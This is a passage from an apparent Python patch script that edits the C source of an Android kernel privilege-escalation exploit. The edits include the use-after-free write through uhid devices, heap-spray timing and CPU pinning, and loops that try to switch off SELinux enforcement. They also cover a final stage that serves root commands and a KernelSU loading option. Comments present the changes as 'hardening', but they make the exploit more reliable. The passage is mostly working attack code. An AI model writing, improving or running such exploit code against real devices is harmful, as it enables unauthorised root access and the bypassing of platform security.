                printf("[*] avc: hybrid round=%d cur_mode=%d cur_delay=%d (sched_n=%d)\n",
                       round + 1, cur_mode, cur_delay, avc_sched_n);

            if (cur_mode == 0) {
                /* newest: target the newest fresh candidate only. */
                int ci = rep_n - 1 - (round % rep_n);
                int wfail = 0;
                int tries = (avc_tries > 0)
                    ? (int)avc_tries : (hybrid ? 1 : 4);

                for (int t = 0; t < tries && !avc_ok; t++) {
                    (void)direct_uaf_write(rb.cand[ci] + 28, spray_n,
                                           spread_ms);
                    spray_drain();
                    sleep_ms_exact(cur_delay);
                    if (write(go, "R", 1) != 1 ||
                        read_full(st, &enf, sizeof(enf)) != 0)
                        break;
                    if (tries > 1) {
                        printf("[timing] avc round=%d mode=%s delay=%d "
                               "elapsed=%ldms try=%d enf=%u cand=%d\n",
                               round + 1, avc_mode_name(cur_mode), cur_delay,
                               now_ms() - g_uaf_trigger_ts_ms, t + 1, enf, ci);
                        printf("[*] avc: newest-cand[%d] try %d enforce=%u\n",
                               ci, t + 1, enf);
                    } else {
                        printf("[timing] avc round=%d mode=%s delay=%d "
                               "elapsed=%ldms enf=%u cand=%d\n",
                               round + 1, avc_mode_name(cur_mode), cur_delay,
                               now_ms() - g_uaf_trigger_ts_ms, enf, ci);
                        printf("[*] avc: newest-cand[%d] enforce=%u\n",
                               ci, enf);
                    }
                    if (enf == 0) avc_ok = 1;
                }
                if (wfail)
                    break;
            } else if (cur_mode == 1) {
                for (int ci = 0; ci < rep_n; ci++) {
                    (void)direct_uaf_write(rb.cand[ci] + 28, spray_n,
                                           spread_ms);
                    spray_drain();
                }
                sleep_ms_exact(cur_delay);
                if (write(go, "R", 1) == 1 &&
                    read_full(st, &enf, sizeof(enf)) == 0) {
                    printf("[timing] avc round=%d mode=%s delay=%d "
                           "elapsed=%ldms try=1 enf=%u\n",
                           round + 1, avc_mode_name(cur_mode), cur_delay,
                           now_ms() - g_uaf_trigger_ts_ms, enf);
                    printf("[*] avc: allcand(%d) sweep enforce=%u\n",
                           rep_n, enf);
                    if (enf == 0) avc_ok = 1;
                }
            } else if (cur_mode == 2) {
                int wfail = 0;
                int tries = (avc_tries > 0)
                    ? (int)avc_tries : (hybrid ? 1 : 2);
                int ci0 = rep_n - 1;
                for (int k = 0; k < rep_n && !avc_ok && !wfail; k++) {
                    int ci = (ci0 - k + rep_n) % rep_n;
                    for (int t = 0; t < tries && !avc_ok; t++) {
                        (void)direct_uaf_write(rb.cand[ci] + 28, spray_n,
                                               spread_ms);
                        spray_drain();
                        sleep_ms_exact(cur_delay);
                        if (write(go, "R", 1) != 1)
                            break;
                        if (read_full(st, &enf, sizeof(enf)) != 0)
                            break;
                        if (tries > 1) {
                            printf("[timing] avc round=%d mode=%s delay=%d "
                                   "elapsed=%ldms try=%d enf=%u cand=%d\n",
                                   round + 1, avc_mode_name(cur_mode), cur_delay,
                                   now_ms() - g_uaf_trigger_ts_ms, t + 1, enf, ci);
                            printf("[*] avc: percan[%d] try %d enforce=%u\n",
                                   ci, t + 1, enf);
                        } else {
                            printf("[timing] avc round=%d mode=%s delay=%d "
                                   "elapsed=%ldms enf=%u cand=%d\n",
                                   round + 1, avc_mode_name(cur_mode), cur_delay,
                                   now_ms() - g_uaf_trigger_ts_ms, enf, ci);
                            printf("[*] avc: percan[%d] enforce=%u\n",
                                   ci, enf);
                        }
                        if (enf == 0) avc_ok = 1;
                    }
                }
                if (wfail)
                    break;
            } else {
                int ci = 0;
                (void)direct_uaf_write(rb.cand[ci] + 28, spray_n,
                                       spread_ms);
                spray_drain();
                sleep_ms_exact(cur_delay);
                if (write(go, "R", 1) == 1 &&
                    read_full(st, &enf, sizeof(enf)) == 0) {
                    printf("[timing] avc round=%d mode=%s delay=%d "
                           "elapsed=%ldms try=1 enf=%u cand=%d\n",
                           round + 1, avc_mode_name(cur_mode), cur_delay,
                           now_ms() - g_uaf_trigger_ts_ms, enf, ci);
                    printf("[*] avc: classic[%d] enforce=%u\n", ci, enf);
                    if (enf == 0) avc_ok = 1;
                }
            }
            if (!avc_ok && hybrid) {
                int inv_ok = 0;
                int inv_fail = 0;

                avc_pending_n = rep_n > 8 ? 8 : rep_n;
                for (int k = 0; k < avc_pending_n; k++)
                    avc_pending[k] = rb.cand[k];
                for (int k = 0; k < rep_n; k++) {
                    if (direct_uaf_write_syn(rb.cand[k], spray_n,
                                             spread_ms) < 0) {
                        fprintf(stderr,
                                "[-] avc: candidate key invalidate failed\n");
                        inv_fail = 1;
                        break;
                    }
                    spray_drain();
                    inv_ok++;
                }
                printf("[*] avc: stage failed; invalidated %d/%d "
                       "candidate key(s)\n", inv_ok, rep_n);
                if (inv_fail)
                    break;
            }
        }
        if (!avc_ok)
            continue;
        break;"""
    if text.count(_sw_old) == 1:
        text = text.replace(_sw_old, _sw_new)

    # ---- source-audit hardening: bounds, errors, validation -------------

    # Trace record parser: never read past `end` (both cred and AVC scanners;
    # the AVC scanner was already replaced above with the fixed AVC_FN).
    _trace_old = (
        "        while (o + 4 <= end) {\n"
        "            unsigned hdr = trace_u32(b, o), tl = hdr & 31, td = hdr >> 5;\n"
        "            size_t total;\n"
        "            int data = 0;\n"
        "            if (tl == 29) {\n"
        "                if (!td)\n"
        "                    break;\n"
        "                total = 4 + trace_u32(b, o + 4);\n"
        "            } else if (tl == 30 || tl == 31) {\n"
        "                total = 8;\n"
        "            } else if (tl == 0) {\n"
        "                total = 4 + trace_u32(b, o + 4);\n"
        "                data = 1;\n"
        "            } else {\n"
        "                total = 4 + tl * 4;\n"
        "                data = 1;\n"
        "            }\n"
        "            size_t p = o + (tl == 0 ? 8 : 4);\n"
        "            if (data && total >= 28 && p + 41 <= end &&\n"
        "                (int)trace_u32(b, p + 4) == pid) {"
    )
    _trace_new = (
        "        while (o + 4 <= end) {\n"
        "            unsigned hdr = trace_u32(b, o), tl = hdr & 31, td = hdr >> 5;\n"
        "            size_t total;\n"
        "            int data = 0;\n"
        "            if (tl == 29) {\n"
        "                if (!td || o + 8 > end)\n"
        "                    break;\n"
        "                total = 4 + (size_t)trace_u32(b, o + 4);\n"
        "            } else if (tl == 30 || tl == 31) {\n"
        "                total = 8;\n"
        "            } else if (tl == 0) {\n"
        "                if (o + 8 > end)\n"
        "                    break;\n"
        "                total = 4 + (size_t)trace_u32(b, o + 4);\n"
        "                data = 1;\n"
        "            } else {\n"
        "                total = 4 + (size_t)tl * 4;\n"
        "                data = 1;\n"
        "            }\n"
        "            if (total < 4 || total > end - o)\n"
        "                break;\n"
        "            size_t p = o + (tl == 0 ? 8 : 4);\n"
        "            if (data && total >= 28 && p + 41 <= end &&\n"
        "                (int)trace_u32(b, p + 4) == pid) {"
    )
    if text.count(_trace_old) != 1:
        die("trace_cred_ptr parser block not found")
    text = text.replace(_trace_old, _trace_new)

    # spray_fire: distribute over the CPUs actually in the affinity mask and
    # write exactly n skbs (previously n/8 per CPU regardless of mask).
    _sf_old = (
        "static int spray_fire(long n, const unsigned char *buf) {\n"
        "    cpu_set_t saved, one;\n"
        "    if (sched_getaffinity(0, sizeof(saved), &saved) < 0)\n"
        "        return -1;\n"
        "    long per_cpu = n / 8;\n"
        "    for (int c = 0; c < 8; c++) {\n"
        "        if (!CPU_ISSET(c, &saved))\n"
        "            continue;\n"
        "        CPU_ZERO(&one);\n"
        "        CPU_SET(c, &one);\n"
        "        sched_setaffinity(0, sizeof(one), &one);\n"
        "        for (long i = 0; i < per_cpu; i++) {\n"
        "            int p = (int)(i % SPRAY_PAIRS);\n"
        "            if (write(spray_fd[p][0], buf, SPRAY_LEN) != (ssize_t)SPRAY_LEN) {\n"
        "                perror(\"spray write\");\n"
        "                sched_setaffinity(0, sizeof(saved), &saved);\n"
        "                return -1;\n"
        "            }\n"
        "        }\n"
        "    }\n"
        "    sched_setaffinity(0, sizeof(saved), &saved);\n"
        "    return 0;\n"
        "}\n"
    )
    _sf_new = (
        "static int spray_fire(long n, const unsigned char *buf) {\n"
        "    cpu_set_t saved, one;\n"
        "    int avail = 0, idx = 0;\n"
        "    long per_cpu, extra;\n"
        "\n"
        "    if (sched_getaffinity(0, sizeof(saved), &saved) < 0)\n"
        "        return -1;\n"
        "    for (int c = 0; c < 8; c++)\n"
        "        if (CPU_ISSET(c, &saved))\n"
        "            avail++;\n"
        "    if (avail <= 0)\n"
        "        return -1;\n"
        "    per_cpu = n / avail;\n"
        "    extra = n % avail;\n"
        "    for (int c = 0; c < 8; c++) {\n"
        "        long count;\n"
        "\n"
        "        if (!CPU_ISSET(c, &saved))\n"
        "            continue;\n"
        "        count = per_cpu + (idx++ < extra ? 1 : 0);\n"
        "        CPU_ZERO(&one);\n"
        "        CPU_SET(c, &one);\n"
        "        if (sched_setaffinity(0, sizeof(one), &one) != 0) {\n"
        "            perror(\"sched_setaffinity\");\n"
        "            sched_setaffinity(0, sizeof(saved), &saved);\n"
        "            return -1;\n"
        "        }\n"
        "        for (long i = 0; i < count; i++) {\n"
        "            int p = (int)(i % SPRAY_PAIRS);\n"
        "            if (write(spray_fd[p][0], buf, SPRAY_LEN) != (ssize_t)SPRAY_LEN) {\n"
        "                perror(\"spray write\");\n"
        "                sched_setaffinity(0, sizeof(saved), &saved);\n"
        "                return -1;\n"
        "            }\n"
        "        }\n"
        "    }\n"
        "    sched_setaffinity(0, sizeof(saved), &saved);\n"
        "    return 0;\n"
        "}\n"
    )
    if text.count(_sf_old) != 1:
        die("spray_fire block not found")
    text = text.replace(_sf_old, _sf_new)

    # wait_child_main: exit on pipe EOF/error (no busy spin), and do not run
    # the final stage when go.flag timed out.
    _wc_read_old = (
        "    for (;;) {\n"
        "        char c;\n"
        "        ssize_t n = read(3, &c, 1);\n"
        "        uint32_t ids[2];\n"
        "        if (n <= 0) {\n"
        "            usleep(10000);\n"
        "            continue;\n"
        "        }\n"
    )
    _wc_read_new = (
        "    for (;;) {\n"
        "        char c;\n"
        "        ssize_t n;\n"
        "        uint32_t ids[2];\n"
        "\n"
        "        do {\n"
        "            n = read(3, &c, 1);\n"
        "        } while (n < 0 && errno == EINTR);\n"
        "        if (n == 0)\n"
        "            _exit(2);  /* parent closed the command pipe */\n"
        "        if (n < 0) {\n"
        "            if (errno == EAGAIN || errno == EWOULDBLOCK) {\n"
        "                usleep(10000);\n"
        "                continue;\n"
        "            }\n"
        "            _exit(2);\n"
        "        }\n"
    )
    if text.count(_wc_read_old) != 1:
        die("wait_child_main read block not found")
    text = text.replace(_wc_read_old, _wc_read_new)

    _wc_flag_old = (
        "            for (int i = 0; i < 1200; i++) {\n"
        "                int gf = open(\"/data/local/tmp/go.flag\", O_RDONLY);\n"
        "                if (gf >= 0) {\n"
        "                    char gb;\n"
        "                    (void)!read(gf, &gb, 1);\n"
        "                    close(gf);\n"
        "                    break;\n"
        "                }\n"
        "                usleep(100000);\n"
        "            }\n"
        "            child_final_stage();\n"
        "            _exit(3);"
    )
    _wc_flag_new = (
        "            int got_flag = 0;\n"
        "            for (int i = 0; i < 1200; i++) {\n"
        "                int gf = open(\"/data/local/tmp/go.flag\",\n"
        "                              O_RDONLY | O_NOFOLLOW | O_CLOEXEC);\n"
        "                if (gf >= 0) {\n"
        "                    char gb;\n"
        "                    if (read(gf, &gb, 1) == 1)\n"
        "                        got_flag = 1;\n"
        "                    close(gf);\n"
        "                    if (got_flag)\n"
        "                        break;\n"
        "                }\n"
        "                usleep(100000);\n"
        "            }\n"
        "            if (!got_flag) {\n"
        "                fprintf(stderr, \"[-] child: go.flag timeout\\n\");\n"
        "                _exit(4);\n"
        "            }\n"
        "            child_final_stage();\n"
        "            _exit(3);"
    )
    if text.count(_wc_flag_old) != 1:
        die("wait_child_main go.flag block not found")
    text = text.replace(_wc_flag_old, _wc_flag_new)

    # read_full: retry EINTR instead of treating it as EOF.
    _rf_old = (
        "    while (got < n) {\n"
        "        ssize_t r = read(fd, p + got, n - got);\n"
        "        if (r <= 0)\n"
        "            return -1;\n"
        "        got += (size_t)r;\n"
        "    }"
    )
    _rf_new = (
        "    while (got < n) {\n"
        "        ssize_t r = read(fd, p + got, n - got);\n"
        "        if (r < 0 && errno == EINTR)\n"
        "            continue;\n"
        "        if (r <= 0)\n"
        "            return -1;\n"
        "        got += (size_t)r;\n"
        "    }"
    )
    if text.count(_rf_old) != 1:
        die("read_full loop not found")
    text = text.replace(_rf_old, _rf_new)

    # spawn_wait_child: close the first pipe when the second pipe fails.
    _sp_old = (
        "    int go[2], st[2];\n"
        "    if (pipe(go) || pipe(st))\n"
        "        return -1;\n"
    )
    _sp_new = (
        "    int go[2], st[2];\n"
        "    if (pipe(go) != 0)\n"
        "        return -1;\n"
        "    if (pipe(st) != 0) {\n"
        "        close(go[0]);\n"
        "        close(go[1]);\n"
        "        return -1;\n"
        "    }\n"
    )
    if text.count(_sp_old) != 1:
        die("spawn_wait_child pipe block not found")
    text = text.replace(_sp_old, _sp_new)

    # direct_uaf_write_ex: prepare the payload and drain previous skbs before
    # freeing the target, then keep free->reclaim and the trigger on one CPU so
    # the freshly freed kmalloc-2048 object stays on that CPU's freelist.
    _du_decl_old = (
        "    unsigned char *spray_buf = malloc(SPRAY_LEN);\n"
        "    int fd_t = -1, fd_p = -1;\n"
        "    int rc = -1;\n"
    )
    _du_decl_new = (
        "    unsigned char *spray_buf = malloc(SPRAY_LEN);\n"
        "    int fd_t = -1, fd_p = -1;\n"
        "    int rc = -1;\n"
        "    cpu_set_t saved_aff, one_aff;\n"
        "    int pinned = 0;\n"
    )
    if text.count(_du_decl_old) != 1:
        die("direct_uaf_write_ex declarations not found")
    text = text.replace(_du_decl_old, _du_decl_new)

    # direct_uaf_write_ex: propagate spray/report failures instead of
    # silently reporting success.
    _du_old = (
        "    uhid_destroy(fd_t);\n"
        "    build_direct_uaf(spray_buf, SPRAY_LEN, target, syn_zero);\n"
        "    spray_drain();\n"
        "    spray_spread(spray_n, spread_ms, spray_buf);\n"
        "    {\n"
        "        unsigned char rep[2] = { 0x02, 0x02 }; /* MUTE_DEVICE=1 */\n"
        "\n"
        "        uhid_input_raw(fd_p, rep, sizeof(rep));\n"
        "    }\n"
        "    usleep(150000);\n"
        "    rc = 0;"
    )
    _du_new = (
        "    build_direct_uaf(spray_buf, SPRAY_LEN, target, syn_zero);\n"
        "    spray_drain();\n"
        "    if (sched_getaffinity(0, sizeof(saved_aff), &saved_aff) < 0) {\n"
        "        perror(\"sched_getaffinity\");\n"
        "        goto out;\n"
        "    }\n"
        "    {\n"
        "        int cpu = sched_getcpu();\n"
        "\n"
        "        if (cpu < 0 || cpu >= CPU_SETSIZE ||\n"
        "            !CPU_ISSET(cpu, &saved_aff)) {\n"
        "            for (cpu = 0; cpu < CPU_SETSIZE; cpu++)\n"
        "                if (CPU_ISSET(cpu, &saved_aff))\n"
        "                    break;\n"
        "        }\n"
        "        if (cpu >= CPU_SETSIZE) {\n"
        "            fprintf(stderr, \"[-] direct_uaf: empty CPU affinity mask\\n\");\n"
        "            goto out;\n"
        "        }\n"
        "        CPU_ZERO(&one_aff);\n"
        "        CPU_SET(cpu, &one_aff);\n"
        "        if (sched_setaffinity(0, sizeof(one_aff), &one_aff) != 0) {\n"
        "            perror(\"sched_setaffinity\");\n"
        "            goto out;\n"
        "        }\n"
        "        pinned = 1;\n"
        "    }\n"
        "    uhid_destroy(fd_t);\n"
        "    if (spray_spread(spray_n, spread_ms, spray_buf) < 0)\n"
        "        goto out;\n"
        "    {\n"
        "        unsigned char rep[2] = { 0x02, 0x02 }; /* MUTE_DEVICE=1 */\n"
        "\n"
        "        if (uhid_input_raw(fd_p, rep, sizeof(rep)) < 0)\n"
        "            goto out;\n"
        "        g_uaf_trigger_ts_ms = now_ms();\n"
        "    }\n"
        "    (void)sched_setaffinity(0, sizeof(saved_aff), &saved_aff);\n"
        "    pinned = 0;\n"
        "    usleep(150000);\n"
        "    rc = 0;"
    )
    if text.count(_du_old) != 1:
        die("direct_uaf_write_ex block not found")
    text = text.replace(_du_old, _du_new)

    _du_out_old = (
        "out:\n"
        "    if (fd_p >= 0) {\n"
        "        uhid_destroy(fd_p);\n"
        "        close(fd_p);\n"
        "    }\n"
        "    if (fd_t >= 0) {\n"
        "        uhid_destroy(fd_t);\n"
        "        close(fd_t);\n"
        "    }\n"
        "    free(spray_buf);\n"
        "    return rc;\n"
        "}\n"
        "\n"
        "static int direct_uaf_write("
    )
    _du_out_new = (
        "out:\n"
        "    if (pinned)\n"
        "        (void)sched_setaffinity(0, sizeof(saved_aff), &saved_aff);\n"
        "    if (fd_p >= 0) {\n"
        "        uhid_destroy(fd_p);\n"
        "        close(fd_p);\n"
        "    }\n"
        "    if (fd_t >= 0) {\n"
        "        uhid_destroy(fd_t);\n"
        "        close(fd_t);\n"
        "    }\n"
        "    free(spray_buf);\n"
        "    return rc;\n"
        "}\n"
        "\n"
        "static int direct_uaf_write("
    )
    if text.count(_du_out_old) != 1:
        die("direct_uaf_write_ex out block not found")
    text = text.replace(_du_out_old, _du_out_new)

    # child_final_stage: report Enforcing restore failures instead of
    # ignoring the write result.
    _ce_old = (
        "    {\n"
        "        int ef = open(\"/sys/fs/selinux/enforce\", O_WRONLY);\n"
        "\n"
        "        if (ef >= 0) {\n"
        "            (void)!write(ef, \"1\", 1);\n"
        "            close(ef);\n"
        "        }\n"
        "    }\n"
        "    /* Serve root commands from this very process: do not exec."
    )
    _ce_new = (
        "    {\n"
        "        int ef = open(\"/sys/fs/selinux/enforce\", O_WRONLY);\n"
        "\n"
        "        if (ef < 0) {\n"
        "            printf(\"[-] restore enforce open errno=%d\\n\", errno);\n"
        "        } else {\n"
        "            if (write(ef, \"1\", 1) != 1)\n"
        "                printf(\"[-] restore enforce write errno=%d\\n\", errno);\n"
        "            close(ef);\n"
        "        }\n"
        "        if (selinux_enforce_now() != 1)\n"
        "            printf(\"[-] enforce still not 1 after restore\\n\");\n"
        "    }\n"
        "    /* Serve root commands from this very process: do not exec."
    )
    if text.count(_ce_old) != 1:
        die("child_final_stage enforce block not found")
    text = text.replace(_ce_old, _ce_new)

    # Pre-create proof files with O_TRUNC|O_NOFOLLOW and check failures.
    _pl_old = (
        "            int lf = open(logs[i], O_CREAT | O_WRONLY, 0666);\n"
        "\n"
        "            if (lf >= 0) {\n"
        "                fchmod(lf, 0666);\n"
        "                close(lf);\n"
        "            }"
    )
    _pl_new = (
        "            int lf = open(logs[i], O_CREAT | O_WRONLY | O_TRUNC |\n"
        "                          O_NOFOLLOW | O_CLOEXEC, 0666);\n"
        "\n"
        "            if (lf < 0) {\n"
        "                fprintf(stderr, \"[-] cannot create %s errno=%d\\n\",\n"
        "                        logs[i], errno);\n"
        "                return 1;\n"
        "            }\n"
        "            if (fchmod(lf, 0666) != 0)\n"
        "                fprintf(stderr, \"[-] chmod %s failed errno=%d\\n\",\n"
        "                        logs[i], errno);\n"
        "            if (close(lf) != 0) {\n"
        "                fprintf(stderr, \"[-] close %s failed errno=%d\\n\",\n"
        "                        logs[i], errno);\n"
        "                return 1;\n"
        "            }"
    )
    if text.count(_pl_old) != 1:
        die("proof log pre-create block not found")
    text = text.replace(_pl_old, _pl_new)

    # Declare final-stage result before step 6.
    _fs_decl_old = "    int avc_ok = 0;\n"
    _fs_decl_new = "    int final_stage_ok = 0;\n\n    int avc_ok = 0;\n"
    if text.count(_fs_decl_old) != 1:
        die("avc_ok declaration not found")
    text = text.replace(_fs_decl_old, _fs_decl_new)
    # Move final_stage_ok declaration to main scope (before step 6 block):
    # the AVC_PARENT marker is at main scope, so this is already a local of
    # main; it is simply declared before step 6/7 and used in step 9.

    # go.flag creation: O_NOFOLLOW + check open/write so a failure fails
    # fast instead of waiting for the child's 120 s timeout.
    _gf_old = (
        "        int gg = open(\"/data/local/tmp/go.flag\",\n"
        "                      O_CREAT | O_WRONLY | O_TRUNC, 0644);\n"
        "\n"
        "        if (gg >= 0) {\n"
        "            (void)!write(gg, \"1\", 1);\n"
        "            close(gg);\n"
        "        }\n"
    )
    _gf_new = (
        "        int gg = open(\"/data/local/tmp/go.flag\",\n"
        "                      O_CREAT | O_WRONLY | O_TRUNC | O_NOFOLLOW |\n"
        "                      O_CLOEXEC, 0644);\n"
        "\n"
        "        if (gg < 0 || write(gg, \"1\", 1) != 1 || close(gg) != 0) {\n"
        "            fprintf(stderr, \"[-] cannot create go.flag errno=%d\\n\",\n"
        "                    errno);\n"
        "            if (gg >= 0)\n"
        "                close(gg);\n"
        "            kill(child, SIGKILL);\n"
        "            return 1;\n"
        "        }\n"
    )
    if text.count(_gf_old) != 1:
        die("go.flag block not found")
    text = text.replace(_gf_old, _gf_new)

    # Final return reflects whether the child final stage actually started.
    _ret_old = (
        "    spray_release();\n"
        "    printf(\"[+] done\\n\");\n"
        "    return 0;\n"
        "}\n"
    )
    _ret_new = (
        "    spray_release();\n"
        "    if (final_stage_ok)\n"
        "        printf(\"[+] done\\n\");\n"
        "    else\n"
        "        printf(\"[-] done with failure\\n\");\n"
        "    return final_stage_ok ? 0 : 1;\n"
        "}\n"
    )
    if text.count(_ret_old) != 1:
        die("main final return block not found")
    text = text.replace(_ret_old, _ret_new)

    # Strict CLI argument validation + updated usage.
    _usage_old = (
        "        \"usage: %s [--spray N] [--spread N MS] [--cpu N] [--syms PATH]\\n\"\n"
    )
    _usage_new = (
        "        \"usage: %s [--spray N] [--spread N MS] [--cpu SPEC] [--syms PATH]\\n\"\n"
        "        \"          [--patch-delay MS] [--avc-mode newest|allcand|percan|classic]\\n\"\n"
        "        \"          [--avc-schedule MODE:ROUNDS[:DELAY],...] [--avc-rounds N]\\n\"\n"
        "        \"          [--avc-tries N] [--attempts N] [--ksud-mode finit_module|late-load]\\n\"\n"
    )
    if text.count(_usage_old) != 1:
        die("usage line not found")
    text = text.replace(_usage_old, _usage_new)

    _helpers = r'''static int parse_long_range(const char *s, long min, long max,
                            long *out) {
    char *end = NULL;
    long v;

    if (!s || !*s)
        return -1;
    errno = 0;
    v = strtol(s, &end, 10);
    if (errno != 0 || end == s || *end != 0 || v < min || v > max)
        return -1;
    *out = v;
    return 0;
}

static int parse_avc_mode_name(const char *m) {
    if (!strcmp(m, "newest"))
        return 0;
    if (!strcmp(m, "allcand"))
        return 1;
    if (!strcmp(m, "percan"))
        return 2;
    if (!strcmp(m, "classic"))
        return 3;
    return -1;
}

static const char *avc_mode_name(int m) {
    if (m == 0)
        return "newest";
    if (m == 1)
        return "allcand";
    if (m == 2)
        return "percan";
    return "classic";
}

static int parse_cpu_spec(const char *spec, int *mask_out) {
    char cbuf[64];
    int mask = 0;
    size_t sl = strlen(spec);
    char *save = NULL;
    char *tok;

    if (sl == 0 || sl >= sizeof(cbuf))
        return -1;
    memcpy(cbuf, spec, sl + 1);
    for (tok = strtok_r(cbuf, ",", &save); tok;
         tok = strtok_r(NULL, ",", &save)) {
        char *dash = strchr(tok, '-');

        if (dash) {
            char abuf[16];
            long a, b;
            size_t alen;

            if (dash == tok || dash[1] == 0 || strchr(dash + 1, '-'))
                return -1;
            alen = (size_t)(dash - tok);
            if (alen >= sizeof(abuf))
                return -1;
            memcpy(abuf, tok, alen);
            abuf[alen] = 0;
            if (parse_long_range(abuf, 0, 7, &a) != 0 ||
                parse_long_range(dash + 1, 0, 7, &b) != 0 || a > b)
                return -1;
            for (long c = a; c <= b; c++)
                mask |= 1 << c;
        } else {
            long c;

            if (parse_long_range(tok, 0, 7, &c) != 0)
                return -1;
            mask |= 1 << c;
        }
    }
    if (mask == 0)
        return -1;
    *mask_out = mask;
    return 0;
}

'''
    _main_anchor = "int main(int argc, char **argv) {\n"
    if text.count(_main_anchor) != 1:
        die("main anchor not found")
    text = text.replace(_main_anchor, _helpers + _main_anchor)

    _cli_start = (
        "    for (int i = 1; i < argc; i++) {\n"
        "        if (!strcmp(argv[i], \"--spray\") && i + 1 < argc)\n"
    )
    _cli_end = "    printf(\"[*] spray=%ld spread=%ldms\\n\", spray_n, spread_ms);"
    cs = text.find(_cli_start)
    ce = text.find(_cli_end)
    if cs < 0 or ce < 0 or ce <= cs:
        die("CLI option parser block not found")
    _cli_new = r'''    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--spray")) {
            if (i + 1 >= argc ||
                parse_long_range(argv[++i], 1, 65536, &spray_n) != 0) {
                fprintf(stderr, "[-] invalid --spray value (1..65536)\n");
                return 2;
            }
        } else if (!strcmp(argv[i], "--spread")) {
            long s_n, s_ms;

            if (i + 2 >= argc ||
                parse_long_range(argv[i + 1], 1, 65536, &s_n) != 0 ||
                parse_long_range(argv[i + 2], 1, 60000, &s_ms) != 0) {
                fprintf(stderr, "[-] invalid --spread values\n");
                return 2;
            }
            spray_n = s_n;
            spread_ms = s_ms;
            i += 2;
        } else if (!strcmp(argv[i], "--cpu")) {
            if (i + 1 >= argc || parse_cpu_spec(argv[++i], &cpu) != 0) {
                fprintf(stderr, "[-] invalid --cpu spec (e.g. 0-7, 0,2)\n");
                return 2;
            }
        } else if (!strcmp(argv[i], "--syms")) {
            if (i + 1 >= argc || !argv[++i][0] ||
                strlen(argv[i]) >= 480) {
                fprintf(stderr, "[-] invalid --syms path\n");
                return 2;
            }
            syms = argv[i];
        } else if (!strcmp(argv[i], "--patch-delay")) {
            if (i + 1 >= argc ||
                parse_long_range(argv[++i], 0, 500,
                                 &patch_delay_ms) != 0) {
                fprintf(stderr, "[-] invalid --patch-delay (0..500)\n");
                return 2;
            }
        } else if (!strcmp(argv[i], "--avc-mode")) {
            if (i + 1 >= argc ||
                (avc_mode = parse_avc_mode_name(argv[++i])) < 0) {
                fprintf(stderr, "[-] invalid --avc-mode\n");
                return 2;
            }
        } else if (!strcmp(argv[i], "--avc-schedule")) {
            char *sv, *pp;

            if (i + 1 >= argc) {
                fprintf(stderr, "[-] missing --avc-schedule value\n");
                return 2;
            }
            sv = argv[++i];
            pp = sv;
            if (*pp) {
                for (;;) {
                    char *cm, *c1, *c2, *delay_s;
                    size_t tl;
                    char tk[64];
                    int md;
                    long rp, dm = -1;

                    if (avc_sched_n >= 16) {
                        fprintf(stderr, "[-] --avc-schedule: too many rounds\n");
                        return 2;
                    }
                    cm = strchr(pp, ',');
                    tl = cm ? (size_t)(cm - pp) : strlen(pp);
                    if (tl == 0 || tl >= sizeof(tk)) {
                        fprintf(stderr, "[-] --avc-schedule: bad entry\n");
                        return 2;
                    }
                    memcpy(tk, pp, tl);
                    tk[tl] = 0;
                    c1 = strchr(tk, ':');
                    if (!c1) {
                        fprintf(stderr, "[-] --avc-schedule: "
                                "use mode:rounds[:delay]\n");
                        return 2;
                    }
                    *c1 = 0;
                    c2 = strchr(c1 + 1, ':');
                    delay_s = NULL;
                    if (c2) {
                        *c2 = 0;
                        delay_s = c2 + 1;
                    }
                    md = parse_avc_mode_name(tk);
                    if (md < 0 ||
                        parse_long_range(c1 + 1, 1, 16, &rp) != 0 ||
                        (delay_s && parse_long_range(delay_s, 0, 500,
                                                     &dm) != 0) ||
                        avc_sched_n + (int)rp > 16) {
                        fprintf(stderr, "[-] --avc-schedule: invalid entry\n");
                        return 2;
                    }
                    for (long rr = 0; rr < rp; rr++) {
                        avc_sched[avc_sched_n].mode = md;
                        avc_sched[avc_sched_n].delay_ms = (int)dm;
                        avc_sched_n++;
                    }
                    if (!cm)
                        break;
                    pp = cm + 1;
                    if (!*pp) {
                        fprintf(stderr, "[-] --avc-schedule: trailing comma\n");
                        return 2;
                    }
                }
            }
        } else if (!strcmp(argv[i], "--avc-rounds") ||
                   !strcmp(argv[i], "--attempts")) {
            if (i + 1 >= argc ||
                parse_long_range(argv[++i], 1, 16, &attempts) != 0) {
                fprintf(stderr, "[-] invalid --avc-rounds/--attempts (1..16)\n");
                return 2;
            }
        } else if (!strcmp(argv[i], "--avc-tries")) {
            if (i + 1 >= argc ||
                parse_long_range(argv[++i], 0, 16, &avc_tries) != 0) {
                fprintf(stderr, "[-] invalid --avc-tries (0..16)\n");
                return 2;
            }
        } else if (!strcmp(argv[i], "--ksud-mode")) {
            char *m;

            if (i + 1 >= argc) {
                fprintf(stderr, "[-] missing --ksud-mode value\n");
                return 2;
            }
            m = argv[++i];
            if (!strcmp(m, "finit_module"))
                ksud_mode = 0;
            else if (!strcmp(m, "late-load"))
                ksud_mode = 1;
            else {
                fprintf(stderr, "[-] invalid --ksud-mode\n");
                return 2;
            }
        } else {
            usage(argv[0]);
            return 2;
        }
    }

'''
    text = text[:cs] + _cli_new + text[ce:]

    # ---- remaining source-audit hardening in exp.c ----------------------
    # Default --cpu mask to CPU0 (upstream default) so standalone runs do
    # not end up with an empty affinity set.
    _anchor = "    int avc_sched_n = 0;\n    int cpu = 0;\n    const char *syms"
    if text.count(_anchor) != 1:
        die("main cpu default anchor not found")
    text = text.replace(
        _anchor,
        "    int avc_sched_n = 0;\n    int cpu = 1;  /* bitmask; default CPU0 */\n"
        "    const char *syms")

    # sleep_ms_exact: report non-EINTR nanosleep failures.
    _old = (
        "    while (nanosleep(&ts, &ts) != 0 && errno == EINTR) {\n"
        "    }\n"
    )
    _new = (
        "    while (nanosleep(&ts, &ts) != 0) {\n"
        "        if (errno != EINTR) {\n"
        "            perror(\"nanosleep\");\n"
        "            return;\n"
        "        }\n"
        "    }\n"
    )
    if text.count(_old) != 1:
        die("sleep_ms_exact loop not found")
    text = text.replace(_old, _new)

    # trace_read_cpu: retry EINTR, stop on EAGAIN and other errors.
    _old = (
        "    while (tot < cap) {\n"
        "        ssize_t n = read(fd, buf + tot, cap - tot);\n"
        "        if (n <= 0)\n"
        "            break;\n"
        "        tot += (size_t)n;\n"
        "    }\n"
    )
    _new = (
        "    while (tot < cap) {\n"
        "        ssize_t n = read(fd, buf + tot, cap - tot);\n"
        "        if (n < 0 && errno == EINTR)\n"
        "            continue;\n"
